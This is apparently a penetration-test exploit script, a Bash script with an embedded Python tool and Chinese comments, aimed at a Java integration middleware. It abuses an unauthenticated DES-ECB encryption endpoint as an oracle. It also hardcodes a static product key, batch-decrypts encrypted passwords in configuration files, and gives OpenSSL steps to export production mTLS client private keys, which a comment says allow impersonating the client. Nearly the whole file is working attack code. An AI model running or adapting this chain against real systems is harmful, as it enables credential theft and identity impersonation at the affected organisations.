#!/usr/bin/env bash
# ================================================================
# PAI 集成中间件（Java，/pai/*）配置加密攻击链
#   A 未鉴权确定性 DES-ECB 加密预言机
#   B 静态 8 字节密钥 -> 离线解密全部 ${KEY:base64} 配置口令
#   C 解出的 PKCS#12 口令 -> 导出上游机构生产 mTLS 客户端私钥
#
# 现场结论（2026-11）：匿名可用、确定性、与生产配置密文逐字节吻合；
# 离线解出的口令能打开生产 PKCS#12（MAC 通过、pkey -check "Key is valid"）。
#
# 用法: bash pai_encriptar.sh http://<HOST>:<PORT> [candidates.txt]
# ================================================================
set -u
BASE="${1:?usage: $0 <BASE_URL> [candidates.txt]}"
CAND="${2:-}"

oracle() { curl -sS --noproxy '*' -m 10 -G "${BASE}/pai/encriptar" --data-urlencode "texto=$1"; }

echo "== A0 匿名可达 =="
curl -sS --noproxy '*' -m 10 -o /dev/null -w 'GET /pai/encriptar -> %{http_code} %{size_download}B\n' \
  -G "${BASE}/pai/encriptar" --data-urlencode "texto="

echo "== A1 确定性 =="
A=$(oracle ABCDEFGH); B=$(oracle ABCDEFGH)
if [ "$A" = "$B" ]; then echo "[+] deterministic: $A"; else echo "[-] 每次不同 -> 随机 IV，只能做密文直接比对"; fi

echo "== A2 ECB 分块特征 =="
echo "ABCDEFGH -> $(oracle ABCDEFGH)"
echo "ABCDEFGI -> $(oracle ABCDEFGI)"
echo "# 判据：末 8 字节块相同、首块全变 => ECB 式逐块独立（不是 CBC/CFB）"

echo "== A3 填充块 / 长度预言机 =="
PAD=$(oracle ''); echo "empty -> $PAD    # 纯填充块 E(0x08*8)"
echo "8B    -> $(oracle AAAAAAAA)"
echo "9B    -> $(oracle AAAAAAAAA)"
echo "# 输出长度恒为 (floor(len/8)+1)*8 字节；末块等于 PAD 说明明文长度是 8 的倍数"

echo "== A4 在线候选比对（可选；有静态密钥后应直接用 B 离线解） =="
if [ -n "$CAND" ]; then
  while IFS= read -r p; do
    [ -z "$p" ] && continue
    printf '%-32s %s\n' "$p" "$(oracle "$p")"
    sleep 0.3
  done < "$CAND"
fi
# 取目标密文：grep -rEo '\$\{[A-Za-z0-9_]+:[^}]+\}' <CONFDIR>/*.yml

# ----------------------------------------------------------------
# B 离线解密
#   KEY 来源：反编译该服务的加解密工具类（Java DESBase64 风格）得到的
#   产品级静态 8 字节 ASCII 密钥。算法 DES / MODE_ECB / PKCS#5。
#   注意：该密钥可能跨部署复用；换目标先用 A1/A2 的一对已知明/密文自检。
#   安全提示：这是产品级静态密钥材料，不要在对外文档中原样保留。
# ----------------------------------------------------------------
cat > pai_des.py <<'PY'
#!/usr/bin/env python3
# 用法:
#   python3 pai_des.py test            # 用一对已知明/密文自检密钥是否正确
#   python3 pai_des.py dec <base64>    # 解密单条
#   python3 pai_des.py scan <CONFDIR>  # 扫 yml/properties 里的 ${*:base64} 批量解密
from base64 import b64decode, b64encode
from Crypto.Cipher import DES
import re, sys, pathlib

KEY = b"kj8hbvu4"   # <== 产品静态 8 字节密钥（现场还原，2026-11）；换实例先 test 校验

def pad(b):
    n = 8 - len(b) % 8
    return b + bytes([n]) * n

def unpad(b):
    n = b[-1]
    if not 1 <= n <= 8 or b[-n:] != bytes([n]) * n:
        raise ValueError("bad PKCS#5 padding")
    return b[:-n]

def enc(s: str) -> str:
    return b64encode(DES.new(KEY, DES.MODE_ECB).encrypt(pad(s.encode()))).decode()

def dec(c: str) -> str:
    return unpad(DES.new(KEY, DES.MODE_ECB).decrypt(b64decode(c))).decode("latin-1")

if sys.argv[1:] == ["test"]:
    # 现场实测样本（合成明文，用于双盲校验）
    got = enc("Zq7Xk2Wp")
    print("enc(Zq7Xk2Wp) =", got, "OK" if got == "qQfzE7PMDBHnxFIT7gzN6A==" else "MISMATCH (密钥不对/该实例换钥)")
elif len(sys.argv) > 2 and sys.argv[1] == "dec":
    print(dec(sys.argv[2]))
elif len(sys.argv) > 2 and sys.argv[1] == "scan":
    pat = re.compile(r"\$\{[A-Za-z0-9_]+:([A-Za-z0-9+/=]{8,})\}")
    for p in pathlib.Path(sys.argv[2]).rglob("*"):
        if p.suffix not in (".yml", ".yaml", ".properties", ".conf", ".xml"):
            continue
        try:
            txt = p.read_text(errors="ignore")
        except Exception:
            continue
        for m in pat.finditer(txt):
            try:
                print(f"{p}: {m.group(1)} -> {dec(m.group(1))!r}")
            except Exception as e:
                print(f"{p}: {m.group(1)} -> [!] {e}")
else:
    print("usage: python3 pai_des.py test | dec <b64> | scan <dir>")
PY

python3 pai_des.py test

# ----------------------------------------------------------------
# C 用解出的口令验证并导出 PKCS#12 客户端私钥
#   OpenSSL 3 处理老 PFX（RC2/3DES + SHA1 MAC）必须加 -legacy
# ----------------------------------------------------------------
# 1) 口令是否真的对（MAC 校验）
#   openssl pkcs12 -in <APP>.pfx -passin 'pass:<解出的口令>' -legacy -noout -info
#      通过: MAC: sha1, Iteration 2000，无 "Mac verify error: invalid password?"
# 2) 私钥与证书是否配对、是否可用
#   openssl pkcs12 -in <APP>.pfx -passin 'pass:<口令>' -legacy -nodes -nocerts | openssl pkey -check -noout
#      通过: Key is valid
# 3) 身份判定
#   openssl pkcs12 -in <APP>.pfx -passin 'pass:<口令>' -legacy -nodes -clcerts
#      subject/issuer/notAfter 即该生产集成身份（可据此冒充客户端）
# 4) 负向对照（证明不是空口令/误命中）
#   openssl pkcs12 -in <APP>.pfx -passin pass: -legacy -noout -info
#   openssl pkcs12 -in <APP>.pfx -passin 'pass:wrong123' -legacy -noout -info
#      两条都应返回 "Mac verify error: invalid password?"

# ----------------------------------------------------------------
# 能力边界（保持诚实）
#   · 该密文只被配置加载器消费；遍历服务 HTTP 端点未发现有请求字段接受该密文
#     => "用 oracle 伪造下游业务请求参数" 不成立，风险是配置口令/证书口令的还原。
#   · 具备配置写权限者仍可伪造任意配置密文（写面风险），但一般不是本条主路径。
#   · 同服务多台部署先验证「同明文同密文」，否则每台密钥不同，密文不可跨机比对。
# ----------------------------------------------------------------